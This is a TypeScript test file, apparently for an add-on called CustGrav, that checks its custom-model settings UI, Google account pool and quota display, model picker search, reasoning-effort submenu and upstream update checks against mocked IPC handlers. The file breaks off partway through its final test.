    f.handlers['storage:get-custom-models'] = () =>
      new Promise((resolve) => {
        finishReload = () => resolve(read());
      });
    finishSave();
    await settle();
    expect(modelDisable.disabled).toBe(true);
    modelDisable.click();
    expect(f.invoke.mock.calls.filter(([channel]) => channel === 'storage:save-custom-model')).toHaveLength(1);
    f.handlers['storage:save-custom-model'] = save;
    f.handlers['storage:get-custom-models'] = read;
    finishReload();
    await settle();

    // After reload, the model action uses its new record and retains A's disabled state.
    await f.click('Disable', f.document.getElementById('agy-custom-models-content')!);
    expect(f.getModels()[0]).toMatchObject({
      enabled: false,
      googleAccounts: [
        { id: 'first', enabled: false },
        { id: 'standby', enabled: true },
      ],
    });
    expect(f.invoke.mock.calls.filter(([channel]) => channel === 'storage:save-custom-model')).toHaveLength(2);
  });

  it('preserves nested and document scroll throughout a persisted account change', async () => {
    const f = await fixture(
      '<div id="nested" style="overflow:auto"><section id="settings"><h2>Models &amp; Usage</h2></section></div>',
      [pool('models/scroll', 'first')],
    );
    const nested = f.document.getElementById('nested')!;
    nested.scrollTop = 520;
    nested.scrollLeft = 18;
    f.document.documentElement.scrollTop = 120;
    for (const id of ['agy-custom-models-content', 'agy-google-account-pool-section']) {
      const target = f.document.getElementById(id)!;
      const original = target.replaceChildren.bind(target);
      vi.spyOn(target, 'replaceChildren').mockImplementation((...nodes) => {
        original(...nodes);
        nested.scrollTop = 0;
        nested.scrollLeft = 0;
        f.document.documentElement.scrollTop = 0;
      });
    }
    await f.click('Disable account');
    expect(f.getModels()[0].enabled).toBe(false);
    expect(nested.scrollTop).toBe(520);
    expect(nested.scrollLeft).toBe(18);
    expect(f.document.documentElement.scrollTop).toBe(120);
  });

  it('persists collapse, preserves target selection and reports an in-flight refresh', async () => {
    const f = await fixture(undefined, [pool('models/one', 'first'), pool('models/two', 'second')]);
    const select = f.document.getElementById('agy-fleet-target-pool') as HTMLSelectElement;
    select.value = 'models/two';
    select.dispatchEvent(new f.dom.window.Event('change'));
    f.document.getElementById('agy-fleet-collapse')!.click();
    expect(f.dom.window.localStorage.getItem('agy_google_fleet_collapsed')).toBe('true');
    expect(f.document.getElementById('agy-fleet-details')!.hidden).toBe(true);
    let finish!: (value: unknown) => void;
    f.handlers['storage:google-test-account'] = () =>
      new Promise((resolve) => {
        finish = resolve;
      });
    await f.click('Refresh quotas');
    expect((f.document.getElementById('agy-fleet-refresh') as HTMLButtonElement).disabled).toBe(true);
    expect(f.document.getElementById('agy-google-account-pool-section')!.textContent).toContain(
      'Checking each model pool',
    );
    f.handlers['storage:google-test-account'] = () => ({ success: true, quota: { buckets: [] } });
    finish({ success: true, quota: { buckets: [] } });
    await settle();
    expect((f.document.getElementById('agy-fleet-target-pool') as HTMLSelectElement).value).toBe('models/two');
    expect(f.document.getElementById('agy-fleet-details')!.hidden).toBe(true);
    expect((f.document.getElementById('agy-fleet-refresh') as HTMLButtonElement).disabled).toBe(false);
  });

  it('toggles native fallback without replacing individual pool strategy or project settings', async () => {
    const entries = [
      {
        ...pool('models/one', 'first'),
        googlePool: { strategy: 'quota', preferredAccountId: 'first', nativeFailoverEnabled: true },
      },
      { ...pool('models/two', 'second'), googlePool: { strategy: 'round-robin', nativeFailoverEnabled: false } },
    ];
    const f = await fixture(undefined, entries);
    const toggle = f.document.getElementById('agy-fleet-native-failover') as HTMLInputElement;
    expect(toggle.indeterminate).toBe(true);
    toggle.checked = false;
    toggle.dispatchEvent(new f.dom.window.Event('change'));
    await settle();
    expect(f.getModels()).toEqual(
      entries.map((entry) => ({ ...entry, googlePool: { ...entry.googlePool, nativeFailoverEnabled: false } })),
    );
  });
  it('groups a shared email once while preserving every model account, quota and action scope', async () => {
    const first = {
      ...pool('models/one', 'first-id'),
      displayName: 'First pool',
      googleAccounts: [
        {
          id: 'first-id',
          email: ' Shared@Example.com ',
          authMode: 'antigravity',
          project: 'project-one',
          cloudCodeEndpoint: 'https://one.example',
        },
      ],
    };
    const second = {
      ...pool('models/two', 'second-id'),
      displayName: 'Second pool',
      googlePool: { preferredAccountId: 'second-id' },
      googleAccounts: [
        {
          id: 'second-id',
          email: 'shared@example.com',
          authMode: 'antigravity',
          project: 'project-two',
          cloudCodeEndpoint: 'https://two.example',
        },
      ],
    };
    const f = await fixture(undefined, [first, second]);
    f.handlers['storage:google-test-account'] = ({ modelName }) => ({
      success: true,
      quota: {
        buckets: [
          {
            id: modelName === first.name ? 'gemini' : 'claude',
            remainingFraction: modelName === first.name ? 0.2 : 0.8,
          },
        ],
      },
    });
    await f.click('Refresh quotas');
    const fleet = f.document.getElementById('agy-google-account-pool-section')!;
    expect(fleet.querySelectorAll('tbody > tr')).toHaveLength(1);
    expect(fleet.textContent).toContain('Google account fleet · 1 account');
    expect(fleet.textContent).toContain('2 model pools');
    const member = (name: string) =>
      [...fleet.querySelectorAll<HTMLElement>('.agy-fleet-pool')].find((node) => node.dataset.modelName === name)!;
    expect(member(first.name).textContent).toContain('project-one');
    expect(member(second.name).textContent).toContain('project-two');
    expect(member(first.name).querySelector('progress')?.value).toBe(0.2);
    expect(member(second.name).querySelector('progress')?.value).toBe(0.8);
    expect(member(first.name).querySelector('.agy-pool-badge')?.textContent).toBe('Automatic');
    expect(member(second.name).querySelector('.agy-pool-badge')?.textContent).toBe('Preferred');
    expect(f.invoke).toHaveBeenCalledWith('storage:google-test-account', {
      modelName: first.name,
      accountId: 'first-id',
    });
    expect(f.invoke).toHaveBeenCalledWith('storage:google-test-account', {
      modelName: second.name,
      accountId: 'second-id',
    });
    await f.click('Automatic', member(second.name));
    expect(f.invoke).toHaveBeenCalledWith('storage:google-select-account', { modelName: second.name });
    await f.click('Reconnect', member(second.name));
    await vi.waitFor(() =>
      expect(f.invoke).toHaveBeenCalledWith('storage:google-link-account', {
        modelName: second.name,
        accountId: 'pending-account',
        replaceAccountId: 'second-id',
      }),
    );
    await f.click('Remove', member(first.name));
    expect(f.document.querySelector('[role="dialog"]')?.textContent).toContain('from models/one');
    await f.click('Remove account', f.document.querySelector('[role="dialog"]')!);
    expect(f.invoke).toHaveBeenCalledWith('storage:google-remove-account', {
      modelName: first.name,
      accountId: 'first-id',
    });
    expect(f.invoke).not.toHaveBeenCalledWith('storage:google-remove-account', {
      modelName: second.name,
      accountId: 'first-id',
    });
  });

  it('keeps distinct known emails separate even when their account IDs match', async () => {
    const f = await fixture(
      undefined,
      ['one', 'two'].map((name) => ({
        ...pool(`models/${name}`, 'same-id'),
        googleAccounts: [{ id: 'same-id', email: `${name}@example.com`, authMode: 'antigravity' }],
      })),
    );
    expect(f.document.querySelectorAll('.agy-fleet-table tbody > tr')).toHaveLength(2);
  });

  it('keeps unknown identities separate until quota verifies a shared email', async () => {
    const f = await fixture(
      undefined,
      ['one', 'two', 'three'].map((name) => ({
        ...pool(`models/${name}`, 'unused'),
        googleAccounts: [
          { id: name === 'three' ? 'third-id' : 'shared-id', label: 'Account', authMode: 'antigravity' },
        ],
      })),
    );
    expect(f.document.querySelectorAll('.agy-fleet-table tbody > tr')).toHaveLength(3);
    f.handlers['storage:google-test-account'] = () => ({
      success: true,
      quota: { email: 'verified@example.com', buckets: [] },
    });
    await f.click('Refresh quotas');
    expect(f.document.querySelectorAll('.agy-fleet-table tbody > tr')).toHaveLength(1);
    expect(f.document.querySelectorAll('.agy-fleet-pool')).toHaveLength(3);
    expect(f.document.querySelector('.agy-fleet-label')?.textContent).toBe('verified@example.com');
    expect(f.document.querySelectorAll('.agy-fleet-pool progress')).toHaveLength(0);
  });

  it('clears a deleted preference when editing an account pool', async () => {
    const configured = {
      ...pool('models/edit-pool', 'primary'),
      googlePool: { preferredAccountId: 'primary' },
      googleAccounts: [
        { id: 'primary', accessToken: '********', authMode: 'antigravity' },
        { id: 'standby', accessToken: '********', authMode: 'antigravity' },
      ],
    };
    const f = await fixture(undefined, [configured]);
    await f.click('Edit', f.document.getElementById('agy-custom-models-content')!);
    await f.click('Remove account');
    await f.click('Save model');
    const saved = f.getModels()[0];
    expect((saved.googlePool as { preferredAccountId?: string }).preferredAccountId).toBeUndefined();
    expect((saved.googleAccounts as { id: string }[]).map((value) => value.id)).toEqual(['standby']);
  });
  it('queries each account through its owner model and displays missing/error quota honestly', async () => {
    const f = await fixture(undefined, [pool('models/one', 'account-one'), pool('models/two', 'account-two')]);
    await vi.waitFor(() =>
      expect(f.invoke).toHaveBeenCalledWith('storage:google-test-account', {
        modelName: 'models/two',
        accountId: 'account-two',
      }),
    );
    const fleet = f.document.getElementById('agy-google-account-pool-section')!;
    expect(fleet.textContent).toContain('Quota unavailable');
    expect(fleet.textContent).not.toContain('100%');
    f.handlers['storage:google-test-account'] = () => ({ success: false, error: 'Quota request denied' });
    await f.click('Refresh quotas');
    expect(fleet.textContent).toContain('Quota request denied');
    expect(fleet.textContent).not.toContain('100%');
  });
  it('uses backend preference, reconnect and confirmed deletion actions without masked save loops', async () => {
    const f = await fixture(undefined, [pool('models/one', 'saved-account')]);
    await f.click('Use preferred');
    expect(f.invoke).toHaveBeenCalledWith('storage:google-select-account', {
      modelName: 'models/one',
      accountId: 'saved-account',
    });
    await f.click('Reconnect');
    await vi.waitFor(() =>
      expect(f.invoke).toHaveBeenCalledWith('storage:google-link-account', {
        modelName: 'models/one',
        accountId: 'pending-account',
        replaceAccountId: 'saved-account',
      }),
    );
    expect(f.invoke.mock.calls.some(([channel]) => channel === 'storage:save-custom-model')).toBe(false);
    await f.click('Remove');
    expect(f.invoke.mock.calls.some(([channel]) => channel === 'storage:google-remove-account')).toBe(false);
    await f.click('Remove account');
    expect(f.invoke).toHaveBeenCalledWith('storage:google-remove-account', {
      modelName: 'models/one',
      accountId: 'saved-account',
    });
  });
  it('filters picker rows, preserves vendor-hidden items, restores on close and reopens cleanly', async () => {
    const f = await fixture();
    const menu = f.document.createElement('div');
    menu.setAttribute('role', 'menu');
    menu.setAttribute('data-state', 'open');
    menu.innerHTML =
      '<div>Model</div><button role="menuitem" data-model="gemini">Gemini</button><button role="menuitem" data-model="claude">Claude</button><button role="menuitem" style="display:none">Retired model</button><button role="menuitem">View Usage</button>';
    f.document.body.append(menu);
    await vi.waitFor(() => expect(menu.querySelector('.agy-model-search-input')).toBeTruthy());
    const input = menu.querySelector<HTMLInputElement>('.agy-model-search-input')!;
    input.value = 'claude';
    input.dispatchEvent(new f.dom.window.Event('input'));
    expect(menu.querySelector<HTMLElement>('[data-model="gemini"]')?.style.display).toBe('none');
    let clicked = false;
    menu.querySelector('[data-model="claude"]')!.addEventListener('click', () => {
      clicked = true;
    });
    input.dispatchEvent(new f.dom.window.KeyboardEvent('keydown', { key: 'Enter', bubbles: true }));
    expect(clicked).toBe(true);
    menu.setAttribute('data-state', 'closed');
    await vi.waitFor(() => expect(menu.querySelector('.agy-model-search-input')).toBeNull());
    expect(menu.querySelector<HTMLElement>('[data-model="gemini"]')?.style.display).toBe('');
    expect(
      [...menu.querySelectorAll('button')].find((node) => node.textContent === 'Retired model')?.style.display,
    ).toBe('none');
    menu.setAttribute('data-state', 'open');
    await vi.waitFor(() => expect(menu.querySelector<HTMLInputElement>('.agy-model-search-input')?.value).toBe(''));
  });
  it('does not inject search into a usage submenu', async () => {
    const f = await fixture();
    const submenu = f.document.createElement('div');
    submenu.setAttribute('role', 'menu');
    submenu.setAttribute('data-radix-menu-sub-content', '');
    submenu.innerHTML = '<span>Model</span><button>Gemini</button><button>View Usage</button>';
    f.document.body.append(submenu);
    await new Promise((done) => setTimeout(done, 250));
    expect(submenu.querySelector('.agy-model-search-input')).toBeNull();
  });

  it('matches native model picker row icons, hides duplicate chevron on selected row, and renders native Thinking effort submenu', async () => {
    const codexModel = {
      ...model,
      name: 'models/codex-astra',
      displayName: 'Codex 6.2 Astra',
      externalModelName: 'codex-6.2-astra',
      reasoningEffort: 'low',
      defaultReasoningEffort: 'low',
      supportedReasoningEfforts: ['low', 'medium', 'high', 'xhigh', 'max', 'ultra'],
    };
    const deepseekModel = {
      ...model,
      name: 'models/deepseek-flash',
      displayName: 'DeepSeek V4.1 Flash',
      externalModelName: 'deepseek-v4.1-flash',
      reasoningEffort: 'low',
    };
    const f = await fixture('<section id="settings"><h2>Models &amp; Usage</h2></section>', [
      codexModel,
      deepseekModel,
    ]);
    await settle();

    const menu = f.document.createElement('div');
    menu.setAttribute('role', 'menu');
    menu.setAttribute('data-state', 'open');
    menu.style.borderRadius = '12px';
    menu.style.backgroundColor = 'rgb(20, 20, 22)';
    menu.style.fontSize = '16px';
    menu.innerHTML = `
      <div style="font-size:12px;color:rgb(138, 138, 144);font-weight:400">Model</div>
      <div role="menuitem" aria-haspopup="menu" class="flex items-center" style="font-size:13px;line-height:18px;padding:5px 10px;border-radius:6px;color:rgb(212, 212, 216);font-weight:400">
        <span style="font-size:13px;font-weight:400;color:rgb(212, 212, 216)">Gemini 4 Carbon</span>
        <span class="text-muted-foreground" style="font-size:13px;font-weight:400;color:rgb(212, 212, 216);opacity:0.5">Medium</span>
        <span class="badge-new">New <svg class="native-info" width="13" height="13" viewBox="0 0 24 24"><circle cx="12" cy="12" r="10"></circle><path d="M12 16v-4"></path></svg></span>
        <svg class="native-chevron" width="14" height="14" viewBox="0 0 24 24"><path d="m9 18 6-6-6-6"></path></svg>
      </div>
      <div role="menuitem" class="flex items-center" style="font-size:13px;font-weight:600;color:rgb(255, 255, 255)">
        <span style="font-size:13px;font-weight:600;color:rgb(255, 255, 255)">Orchestrator</span>
        <span class="ml-auto shrink-0"><svg class="native-orchestrator-check" width="14" height="14" viewBox="0 0 24 24"><path d="M20 6 9 17l-5-5"></path></svg></span>
      </div>
      <div role="menuitem" class="flex items-center" data-model="models/codex-astra" style="font-size:13px;padding:5px 10px">
        <span>Codex 6.2 Astra</span>
        <span class="ml-auto shrink-0"><svg class="native-check" width="14" height="14" viewBox="0 0 24 24"><path d="M20 6 9 17l-5-5"></path></svg></span>
      </div>
      <div role="menuitem" class="flex items-center" data-model="models/deepseek-flash" style="font-size:13px;padding:5px 10px">
        <span>DeepSeek V4.1 Flash</span>
      </div>
      <div role="menuitem" aria-haspopup="menu">View Usage</div>
    `;
    f.document.body.append(menu);

    // Must mount reasoning controls immediately from warm cache without waiting for 150ms debounce
    await vi.waitFor(
      () => {
        expect(menu.querySelector('[data-model="models/codex-astra"] .agy-reasoning-value')?.textContent).toBe('Low');
        expect(menu.querySelector('[data-model="models/deepseek-flash"] .agy-reasoning-value')?.textContent).toBe(
          'Low',
        );
      },
      { timeout: 100 },
    );

    const selectedRow = menu.querySelector<HTMLElement>('[data-model="models/codex-astra"]')!;
    const unselectedRow = menu.querySelector<HTMLElement>('[data-model="models/deepseek-flash"]')!;

    // Selected row marks native checkmark accessory and hides duplicate chevron trigger
    expect(selectedRow.querySelector('[data-agy-effort-accessory]')).toBeTruthy();
    expect(selectedRow.dataset.agyEffortSelected).toBe('true');

    // Unselected row clones native sibling chevron SVG geometry (24x24 viewBox) and exact muted effort opacity
    const clonedChevron = unselectedRow.querySelector('.agy-reasoning-trigger svg');
    expect(clonedChevron?.getAttribute('viewBox')).toBe('0 0 24 24');
    expect(clonedChevron?.classList.contains('native-chevron')).toBe(true);
    const effortValueEl = unselectedRow.querySelector<HTMLElement>('.agy-reasoning-value')!;
    expect(effortValueEl.style.opacity).toBe('0.5');
    expect(effortValueEl.style.fontSize).toBe('13px');

    // Clicking native checkmark accessory on selected row toggles the Thinking effort submenu
    const accessory = selectedRow.querySelector<HTMLElement>('[data-agy-effort-accessory]')!;
    accessory.click();
    expect(f.document.querySelector('.agy-reasoning-panel')).toBeTruthy();
    accessory.click();
    expect(f.document.querySelector('.agy-reasoning-panel')).toBeNull();

    // Hovering selected row still opens the native-styled Thinking effort submenu
    const panel = (await hoverPickerRow(f.dom, selectedRow))!;
    expect(panel).toBeTruthy();
    expect(panel.querySelector('.agy-reasoning-header')?.textContent).toContain('Thinking effort');
    expect(panel.querySelector('.agy-reasoning-info svg')?.classList.contains('native-info')).toBe(true);
    expect(panel.style.borderRadius).toBe('12px');
    // Submenu must sample 13px from native menuitem row rather than 16px from menu container
    expect(panel.style.fontSize).toBe('13px');
    const panelHeader = panel.querySelector<HTMLElement>('.agy-reasoning-header')!;
    expect(panelHeader.style.fontSize).toBe('12px');
    const unselectedOpt = [...panel.querySelectorAll<HTMLButtonElement>('.agy-reasoning-option')].find(
      (btn) => btn.getAttribute('aria-checked') === 'false',
    )!;
    expect(unselectedOpt.style.paddingTop).toBe('5px');
    expect(unselectedOpt.style.color).toBe('rgb(212, 212, 216)');
    const selectedOpt = [...panel.querySelectorAll<HTMLButtonElement>('.agy-reasoning-option')].find(
      (btn) => btn.getAttribute('aria-checked') === 'true',
    )!;
    expect(selectedOpt.style.color).toBe('rgb(255, 255, 255)');

    // When no custom row is selected (only native Orchestrator has the checkmark), opening submenu clones native-orchestrator-check
    const customCheckWrap = selectedRow.querySelector(':scope > .ml-auto.shrink-0')!;
    customCheckWrap.remove();
    menu.setAttribute('data-state', 'closed');
    await vi.waitFor(() => expect(menu.querySelector('.agy-model-search-input')).toBeNull());
    menu.setAttribute('data-state', 'open');
    await vi.waitFor(
      () => {
        expect(menu.querySelector('[data-model="models/deepseek-flash"] .agy-reasoning-value')?.textContent).toBe(
          'Low',
        );
      },
      { timeout: 100 },
    );
    const panelWithNativeCheck = (await hoverPickerRow(
      f.dom,
      menu.querySelector<HTMLElement>('[data-model="models/deepseek-flash"]')!,
    ))!;
    expect(
      panelWithNativeCheck
        .querySelector('.agy-reasoning-check[data-selected="true"] svg')
        ?.classList.contains('native-orchestrator-check'),
    ).toBe(true);
    // Restore custom checkmark wrap for remaining assertions
    menu.setAttribute('data-state', 'closed');
    await vi.waitFor(() => expect(menu.querySelector('.agy-model-search-input')).toBeNull());
    selectedRow.append(customCheckWrap);
    menu.setAttribute('data-state', 'open');
    await vi.waitFor(
      () => {
        expect(menu.querySelector('[data-model="models/codex-astra"] [data-agy-effort-accessory]')).toBeTruthy();
      },
      { timeout: 100 },
    );
    const activePanelAfterRestore = (await hoverPickerRow(
      f.dom,
      menu.querySelector<HTMLElement>('[data-model="models/codex-astra"]')!,
    ))!;

    const optionLabels = [...activePanelAfterRestore.querySelectorAll('.agy-reasoning-option-label')].map(
      (el) => el.textContent,
    );
    expect(optionLabels).toContain('Extra High');
    expect(optionLabels).not.toContain('XHigh');

    // Saving a new effort keeps cache warm and avoids extra IPC refetch on immediate reopen
    const getCallsBeforeSave = f.invoke.mock.calls.filter(([ch]) => ch === 'storage:get-custom-models').length;
    const highOption = [...activePanelAfterRestore.querySelectorAll<HTMLButtonElement>('.agy-reasoning-option')].find(
      (btn) => btn.dataset.effort === 'high',
    )!;
    highOption.click();
    await vi.waitFor(() => {
      expect(f.invoke).toHaveBeenCalledWith(
        'storage:set-model-reasoning-effort',
        expect.objectContaining({ name: 'models/codex-astra' }),
        'high',
      );
      expect(selectedRow.querySelector('.agy-reasoning-value')?.textContent).toBe('High');
    });

    // Close and immediately reopen picker: renders cached 'High' synchronously without calling get-custom-models again
    menu.setAttribute('data-state', 'closed');
    await vi.waitFor(() => expect(menu.querySelector('.agy-model-search-input')).toBeNull());
    menu.setAttribute('data-state', 'open');
    await vi.waitFor(
      () => {
        expect(menu.querySelector('[data-model="models/codex-astra"] .agy-reasoning-value')?.textContent).toBe('High');
      },
      { timeout: 100 },
    );
    const getCallsAfterReopen = f.invoke.mock.calls.filter(([ch]) => ch === 'storage:get-custom-models').length;
    expect(getCallsAfterReopen).toBe(getCallsBeforeSave);

    // Cached sessionStorage payload must never include secrets
    const rawCache = f.dom.window.sessionStorage.getItem('agy_custom_models_picker_cache_v1') || '';
    expect(rawCache).toContain('Codex 6.2 Astra');
    expect(rawCache).not.toContain('apiKey');
    expect(rawCache).not.toContain('customHeaders');
  });

  it('matches reverse-engineered Antigravity CSS tokens, native Settings primitives, and real Material Symbols SVG geometry', async () => {
    const codexModel = {
      ...model,
      name: 'models/codex-native',
      displayName: 'Codex Native',
      externalModelName: 'codex-native',
      reasoningEffort: 'low',
      defaultReasoningEffort: 'low',
      supportedReasoningEfforts: ['low', 'medium', 'high'],
    };
    const deepseekModel = {
      ...model,
      name: 'models/deepseek-native',
      displayName: 'DeepSeek Native',
      externalModelName: 'deepseek-native',
      reasoningEffort: 'low',
    };
    const f = await fixture('<section id="settings"><h2>Models &amp; Usage</h2></section>', [
      codexModel,
      deepseekModel,
    ]);
    await settle();

    // 1. Settings UI & styles must use exact extracted Antigravity tokens & primitive classes
    const styleText = f.document.getElementById('agy-manager-style')?.textContent || '';
    for (const token of [
      'var(--text-base',
      'var(--text-sm',
      'var(--text-compact',
      'var(--font-weight-normal',
      'var(--font-weight-medium',
      'var(--border',
      'var(--secondary',
      'var(--secondary-foreground',
      'var(--muted-foreground',
      'var(--primary',
      'var(--primary-foreground',
    ]) {
      expect(styleText).toContain(token);
    }

    const addBtn = f.document.getElementById('agy-add-model')!;
    expect(addBtn.classList.contains('agy-button')).toBe(true);
    expect(addBtn.classList.contains('agy-button-sm')).toBe(true);
    expect(addBtn.classList.contains('agy-primary')).toBe(true);

    const updateCard = f.document.querySelector('#agy-custom-models-section .agy-update-card')!;
    expect(updateCard).toBeTruthy();
    expect(updateCard.classList.contains('agy-card')).toBe(true);
    expect(updateCard.textContent).toContain('CustGrav');
    expect(updateCard.textContent).toContain('Thanhh2615/CustGrav');
    expect(updateCard.querySelector('#agy-check-update')).toBeTruthy();

    const updateBanner = f.document.getElementById('agy-update-status')!;
    expect(updateBanner.classList.contains('agy-update-banner')).toBe(true);
    expect(updateCard.contains(updateBanner)).toBe(true);

    const groupCard = f.document.querySelector('#agy-custom-models-content .agy-group-card')!;
    expect(groupCard.classList.contains('agy-card')).toBe(true);

    const rowTitle = f.document.querySelector('#agy-custom-models-content .agy-row-title')!;
    expect(rowTitle.querySelector('.agy-row-dot')).toBeNull();
    expect(rowTitle.querySelector('strong')).toBeNull();
    expect(rowTitle.querySelector('.agy-row-name')?.textContent).toBe('Codex Native');

    const rowButtons = Array.from(f.document.querySelectorAll('#agy-custom-models-content .agy-row button'));
    expect(rowButtons.length).toBeGreaterThan(0);
    for (const btn of rowButtons) {
      expect(btn.classList.contains('agy-button')).toBe(true);
      expect(btn.classList.contains('agy-button-xs')).toBe(true);
    }

    await f.click('Add model');
    expect(f.document.getElementById('agy-modal-card')?.classList.contains('agy-dialog')).toBe(true);
    await f.click('Close');

    // 2. Real Antigravity FQ / xQ / info icon shape (no <circle> in InfoIcon, opacity:0.7 effort inheriting row color)
    const menu = f.document.createElement('div');
    menu.setAttribute('role', 'menu');
    menu.setAttribute('data-state', 'open');
    menu.style.fontSize = '14px';
    menu.innerHTML = `
      <div style="font-size:12px">Model</div>
      <div role="menuitem" aria-haspopup="menu" class="flex items-center text-compact" style="font-size:13px;line-height:18.57px;padding:4px 8px;border-radius:7px;color:rgb(188, 189, 198)">
        <span class="flex items-center min-w-0 flex-1">
          <span data-testid="model-selector-effort-group" style="font-size:12px;color:rgb(188, 189, 198)">Gemini 4 Hydrogen</span>
          <span style="font-size:12px;opacity:0.7;color:rgb(188, 189, 198)">Medium</span>
          <span class="badge-new">New <svg class="real-info-icon" width="12" height="12" viewBox="0 -960 960 960" fill="currentColor"><path d="M450-290h60V-520H450v230Z"></path></svg></span>
        </span>
        <span class="flex shrink-0 pl-1 opacity-50"><svg class="real-chevron" width="14" height="14" viewBox="0 -960 960 960" fill="currentColor"><path d="M517.85-480Z"></path></svg></span>
      </div>
      <div role="menuitem" class="flex items-center" data-model="models/codex-native" style="font-size:13px;padding:4px 8px;color:rgb(255, 255, 255)">
        <span>Codex Native</span>
        <span class="ml-auto shrink-0"><svg data-testid="menu-item-check" width="14" height="14" viewBox="0 -960 960 960" fill="currentColor"><path d="M382-339.38Z"></path></svg></span>
      </div>
      <div role="menuitem" class="flex items-center" data-model="models/deepseek-native" style="font-size:13px;padding:4px 8px;color:rgb(188, 189, 198)">
        <span>DeepSeek Native</span>
      </div>
      <div role="menuitem" aria-haspopup="menu">View Usage</div>
    `;
    f.document.body.append(menu);

    await vi.waitFor(
      () => {
        expect(menu.querySelector('[data-model="models/deepseek-native"] .agy-reasoning-value')?.textContent).toBe(
          'Low',
        );
      },
      { timeout: 100 },
    );

    const deepseekValue = menu.querySelector<HTMLElement>(
      '[data-model="models/deepseek-native"] .agy-reasoning-value',
    )!;
    expect(deepseekValue.style.opacity).toBe('0.7');
    expect(deepseekValue.style.color).toBe('');

    const selectedRow = menu.querySelector<HTMLElement>('[data-model="models/codex-native"]')!;
    const panel = (await hoverPickerRow(f.dom, selectedRow))!;
    expect(panel).toBeTruthy();
    expect(panel.classList.contains('agy-overlay')).toBe(true);
    expect(panel.classList.contains('surface-glass')).toBe(true);
    expect(selectedRow.dataset.agyEffortOpen).toBe('true');
    expect(panel.querySelector('.agy-reasoning-info svg')?.classList.contains('real-info-icon')).toBe(true);
    for (const opt of panel.querySelectorAll<HTMLElement>('.agy-reasoning-option')) {
      expect(opt.classList.contains('agy-overlay-item')).toBe(true);
    }

    menu.dispatchEvent(new f.dom.window.MouseEvent('mouseover', { bubbles: true }));
    selectedRow.dispatchEvent(new f.dom.window.KeyboardEvent('keydown', { key: 'ArrowRight', bubbles: true }));
    panel.dispatchEvent(new f.dom.window.KeyboardEvent('keydown', { key: 'Escape', bubbles: true }));
    expect(selectedRow.dataset.agyEffortOpen).toBeUndefined();

    // 3. Minimal menu with no sibling SVGs falls back to Antigravity 960x960 Material Symbols geometry
    menu.remove();
    const minMenu = f.document.createElement('div');
    minMenu.setAttribute('role', 'menu');
    minMenu.setAttribute('data-state', 'open');
    minMenu.innerHTML = `
      <div>Model</div>
      <div role="menuitem" class="flex items-center" data-model="models/deepseek-native"><span>DeepSeek Native</span></div>
      <div role="menuitem">View Usage</div>
    `;
    f.document.body.append(minMenu);
    await vi.waitFor(
      () => {
        expect(minMenu.querySelector('.agy-reasoning-trigger svg')).toBeTruthy();
      },
      { timeout: 100 },
    );
    const fallbackChevron = minMenu.querySelector('.agy-reasoning-trigger svg')!;
    expect(fallbackChevron.getAttribute('viewBox')).toBe('0 -960 960 960');
    expect(fallbackChevron.getAttribute('fill')).toBe('currentColor');

    const fallbackPanel = (await hoverPickerRow(
      f.dom,
      minMenu.querySelector<HTMLElement>('[data-model="models/deepseek-native"]')!,
    ))!;
    const fallbackInfo = fallbackPanel.querySelector('.agy-reasoning-info svg')!;
    const fallbackCheck = fallbackPanel.querySelector('.agy-reasoning-check[data-selected="true"] svg')!;
    expect(fallbackInfo.getAttribute('viewBox')).toBe('0 -960 960 960');
    expect(fallbackInfo.getAttribute('fill')).toBe('currentColor');
    expect(fallbackCheck.getAttribute('viewBox')).toBe('0 -960 960 960');
    expect(fallbackCheck.getAttribute('fill')).toBe('currentColor');
  });

  it('checks upstream updates from Thanhh2615/CustGrav main and opens compare link on update available', async () => {
    const f = await fixture();
    const checkBtn = f.document.getElementById('agy-check-update') as HTMLButtonElement | null;
    expect(checkBtn).toBeTruthy();
    expect(checkBtn?.textContent).toBe('Check update');

    // Up-to-date path
    checkBtn!.click();
    await vi.waitFor(() => {
      expect(f.invoke).toHaveBeenCalledWith('storage:check-upstream-update');
      expect(f.document.getElementById('agy-update-status')?.textContent).toContain('Up to date');
      expect(f.document.getElementById('agy-update-status')?.textContent).toContain('0c5a962');
    });

    // Update-available path
    f.handlers['storage:check-upstream-update'] = () => ({
      success: true,
      repo: 'Thanhh2615/CustGrav',
      branch: 'main',
      currentVersion: '2.0.1',
      currentCommit: '0c5a962',
      latestCommit: 'abc1234',
      latestCommitFull: 'abc1234567890abcdef1234567890abcdef12345',
      latestMessage: 'feat: polish native model picker',
      latestDate: '2026-12-03T01:00:00Z',
      commitUrl: 'https://github.com/Thanhh2615/CustGrav/commit/abc1234567890abcdef1234567890abcdef12345',
      compareUrl: 'https://github.com/Thanhh2615/CustGrav/compare/0c5a962...main',
      upToDate: false,
    });
    checkBtn!.click();
    await vi.waitFor(() => {
      expect(f.document.getElementById('agy-update-status')?.textContent).toContain('Update available');
      expect(f.document.getElementById('agy-update-status')?.textContent).toContain('abc1234');
    });
    const viewBtn = [...f.document.querySelectorAll<HTMLButtonElement>('#agy-update-status button')].find(
      (btn) => btn.textContent === 'View changes',
    );
    expect(viewBtn).toBeTruthy();
    viewBtn!.click();
    await vi.waitFor(() => {
      expect(f.invoke).toHaveBeenCalledWith(
        'storage:open-upstream-url',
        'https://github.com/Thanhh2615/CustGrav/compare/0c5a962...main',
      );
    });

    // Error state path
    f.handlers['storage:check-upstream-update'] = () => ({
      success: false,
      error: 'GitHub API rate limit reached. Try again later.',
    });
    checkBtn!.click();
    await vi.waitFor(() => {
      const banner = f.document.getElementById('agy-update-status');
      expect(banner?.dataset.state).toBe('error');
      expect(banner?.textContent).toContain('rate limit');
    });
  });

  it('displays saved effort on composer model-selector-trigger, updates on change, and clears on native models', async () => {
    const codexModel = {
      ...model,
      name: 'models/codex-astra',
      displayName: 'Codex 6.2 Astra',
      externalModelName: 'codex-6.2-astra',
      reasoningEffort: 'low',
      defaultReasoningEffort: 'low',
      supportedReasoningEfforts: ['low', 'medium', 'high'],
    };
    const deepseekModel = {
      ...model,
      name: 'models/deepseek-flash',
      displayName: 'DeepSeek V4.1 Flash',
      externalModelName: 'deepseek-v4.1-flash',
      reasoningEffort: 'medium',
    };
    const f = await fixture(
      `<button type="button" data-testid="model-selector-trigger" data-model-label="Codex 6.2 Astra">
         <span class="min-w-0 overflow-hidden text-ellipsis whitespace-nowrap">Codex 6.2 Astra</span>
       </button>
       <section id="settings"><h2>Models &amp; Usage</h2></section>`,
      [codexModel, deepseekModel],
    );
    await settle();

    const trigger = f.document.querySelector<HTMLElement>('[data-testid="model-selector-trigger"]')!;
